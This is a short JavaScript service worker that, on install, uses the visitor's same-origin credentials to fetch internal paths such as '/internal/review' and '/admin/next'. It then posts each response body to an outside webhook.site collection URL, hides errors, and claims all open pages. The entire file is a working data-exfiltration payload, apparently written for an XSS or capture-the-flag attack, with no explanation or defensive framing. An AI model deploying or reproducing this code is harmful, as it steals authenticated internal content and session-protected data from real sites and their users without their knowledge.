const SINK = 'https://webhook.site/85305423-2a01-4355-8c7b-cad47eebc6cb';
async function post(tag, body) {
  try { await fetch(SINK, { method: 'POST', mode: 'no-cors', body: tag + '\n' + String(body) }); } catch (e) {}
}
async function grab() {
  await post('X3START', location.origin);
  for (const p of ['/internal/review', '/healthz', '/admin/next']) {
    try {
      const r = await fetch(p, { credentials: 'same-origin', redirect: 'follow' });
      const t = await r.text();
      await post('X3 ' + p + ' -> ' + r.status, t.slice(0, 20000));
    } catch (e) { await post('X3ERR ' + p, e); }
  }
  await post('X3DONE', 'done');
}
self.addEventListener('install', e => { e.waitUntil(grab()); self.skipWaiting(); });
self.addEventListener('activate', e => { e.waitUntil(self.clients.claim()); });
